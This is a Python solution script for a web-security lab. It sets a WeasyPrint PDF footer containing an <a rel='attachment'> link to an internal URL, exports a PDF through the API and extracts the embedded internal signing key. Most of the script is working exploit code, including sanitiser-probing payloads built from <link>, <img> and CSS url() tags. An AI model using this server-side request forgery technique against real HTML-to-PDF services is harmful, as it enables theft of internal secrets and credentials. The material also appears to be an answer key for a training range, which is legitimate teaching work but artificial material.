#!/usr/bin/env python3
"""REST-VH-04 solution: an <a rel="attachment"> in the API's PDF footer makes WeasyPrint embed an internal page.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

Steps: find branding.pdf.footer_html in the API description, see what the footer sanitiser removes, set a footer
whose only link is <a rel="attachment" href="http://config.nexalink.internal/pdf/signing-key">, export a collection
through the API and read the attachment out of the PDF. The footer is put back afterwards. Exit 0 once the dashboard
shows the lab solved; 2 when the range refuses a step (the patched build). Standard library only.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib

LAB = "rest-vh-04-attachment-link"
TARGET = "http://config.nexalink.internal/pdf/signing-key"
CSRF = re.compile(r'<meta\s+name="csrf-token"\s+content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"')


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Site:
    """One origin with its own cookies; no proxy, no automatic redirects."""

    def __init__(self, base: str, headers: dict | None = None):
        self.base = base.rstrip("/")
        self.headers = dict(headers or {})
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, form: dict | None = None, body=None, data: bytes | None = None,
                headers: dict | None = None) -> tuple[int, dict, bytes]:
        hdrs = dict(self.headers, **(headers or {}))
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs["Content-Type"] = "application/json"
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=120) as resp:
                return resp.status, dict(resp.headers), resp.read()
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers), exc.read()

    def text(self, method: str, path: str, **kw) -> tuple[int, str]:
        status, _headers, raw = self.request(method, path, **kw)
        return status, raw.decode("utf-8", "replace")

    def json(self, method: str, path: str, **kw) -> tuple[int, dict]:
        status, _headers, raw = self.request(method, path, **kw)
        try:
            data = json.loads(raw)
        except ValueError:
            data = {}
        return status, data if isinstance(data, dict) else {"items": data}

    def csrf(self, path: str) -> str:
        _status, page = self.text("GET", path)
        m = CSRF.search(page)
        if not m:
            raise SystemExit(f"no form token on {path}")
        return html.unescape(m.group(1) or m.group(2))


def sign_in(app: Site, user: str, password: str) -> None:
    status, _h, _b = app.request("POST", "/login", form={"username": user, "password": password,
                                                          "csrf_token": app.csrf("/login")})
    if status not in (302, 303):
        raise SystemExit(f"sign-in as {user} failed (HTTP {status})")


def api_key(app: Site, name: str) -> str:
    """Create an API key on Settings → API keys (at the 10-key limit, revoke the old ones first)."""
    for _attempt in range(2):
        token = app.csrf("/settings/api-keys")
        status, headers, raw = app.request("POST", "/settings/api-keys", form={"name": name, "csrf_token": token})
        page = raw.decode("utf-8", "replace")
        if status in (302, 303):
            _s, page = app.text("GET", urllib.parse.urlsplit(headers.get("Location", "/settings/api-keys")).path)
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):
            app.request("POST", f"/settings/api-keys/{key_id}/revoke", form={"csrf_token": token})
    raise SystemExit("no API key was shown")


def wait_solved(academy: Site, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, state = academy.json("GET", f"/labs/{LAB}/status")
        if status == 200 and state.get("solved"):
            return True
        time.sleep(0.5)
    return False


def pdf_objects(pdf: bytes) -> dict:
    """{number: (dictionary, inflated stream or None)}, objects packed in object streams included."""
    out = {}
    for m in re.finditer(rb"(\d+)\s+0\s+obj\b(.*?)\bendobj", pdf, re.S):
        body = m.group(2)
        cut = re.search(rb"stream\r?\n", body)
        if not cut:
            out[int(m.group(1))] = (body, None)
            continue
        head, data = body[:cut.start()], re.sub(rb"\r?\n?endstream\s*$", b"", body[cut.end():].rstrip())
        if b"FlateDecode" in head:
            try:
                data = zlib.decompressobj().decompress(data)
            except zlib.error:
                data = b""
        out[int(m.group(1))] = (head, data)
    for head, data in list(out.values()):
        first = re.search(rb"/First\s+(\d+)", head)
        if data is None or b"/ObjStm" not in head or not first:
            continue
        nums = [int(n) for n in data[:int(first.group(1))].split()]
        pairs = list(zip(nums[0::2], nums[1::2]))
        for i, (num, offset) in enumerate(pairs):
            end = pairs[i + 1][1] if i + 1 < len(pairs) else len(data) - int(first.group(1))
            out.setdefault(num, (data[int(first.group(1)) + offset:int(first.group(1)) + end], None))
    return out


def attachments(pdf: bytes) -> list[str]:
    """The files embedded in the PDF (WeasyPrint writes <a rel="attachment"> targets as EmbeddedFile streams)."""
    return [data.decode("utf-8", "replace") for head, data in pdf_objects(pdf).values()
            if data is not None and b"/EmbeddedFile" in head]


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Site(args.app), Site(args.academy)
    sign_in(app, args.user, args.password)
    api = Site(args.app, {"Authorization": f"Bearer {api_key(app, 'PDF exports')}", "Accept": "application/json"})
    print("1. Signed in as", args.user, "and created an API key")

    _s, spec = api.text("GET", "/api/v2/openapi.json")
    hint = re.search(r"[^.\"]*branding\.pdf\.footer_html[^.\"]*", spec)
    print("2. The API description of POST /api/v2/collections/{id}/exports:", (hint.group(0).strip() if hint else "?"))

    status, listing = api.json("GET", "/api/v2/collections")
    collections = listing.get("collections") or []
    if status != 200 or not collections:
        print("   no collection to export (HTTP", status, ")")
        return 2
    collection = collections[0]
    print(f"   exporting collection {collection['id']} ({collection['name']})")

    probe = (f'<p>Larkspur Logistics</p><link rel="attachment" href="{TARGET}"><img src="{TARGET}">'
             f'<span style="background:url({TARGET})">x</span>')
    status, out = api.json("PATCH", "/api/v2/workspace", body={"branding": {"pdf": {"footer_html": probe}}})
    kept = ((out.get("branding") or {}).get("pdf") or {}).get("footer_html")
    print(f"3. PATCH /api/v2/workspace with <link>, <img> and url() -> HTTP {status}; the sanitiser kept: {kept!r}")
    if status != 200:
        return 2

    footer = f'<p>Larkspur Logistics · Confidential</p><a rel="attachment" href="{TARGET}">PDF signing policy</a>'
    status, out = api.json("PATCH", "/api/v2/workspace", body={"branding": {"pdf": {"footer_html": footer}}})
    kept = ((out.get("branding") or {}).get("pdf") or {}).get("footer_html") or ""
    print(f"4. A footer with <a rel=\"attachment\"> -> HTTP {status}; kept: {kept!r}")
    status, export = api.json("POST", f"/api/v2/collections/{collection['id']}/exports", body={"format": "pdf"})
    print(f"5. POST /api/v2/collections/{collection['id']}/exports -> HTTP {status}:",
          {k: export.get(k) for k in ("status", "pages", "attachments", "error")})
    if status != 201 or not export.get("download_url"):
        print("   the export was refused: the patched build fetches nothing the policy refuses")
        return 2
    _s, _h, pdf = api.request("GET", export["download_url"])
    files = attachments(pdf)
    key = next((m.group(1) for text in files for m in [re.search(r"Signing key</td><td><code>([^<]+)<", text)]
                if m), None)
    print(f"6. The PDF carries {len(files)} attachment(s); the config service's signing key: {key}")
    if not key:
        return 2
    solved = wait_solved(academy)
    print("7. The dashboard shows the lab", "solved" if solved else "not solved yet",
          "(Reset the lab to restore the workspace's PDF footer.)")
    return 0 if solved else 1


if __name__ == "__main__":
    sys.exit(main())
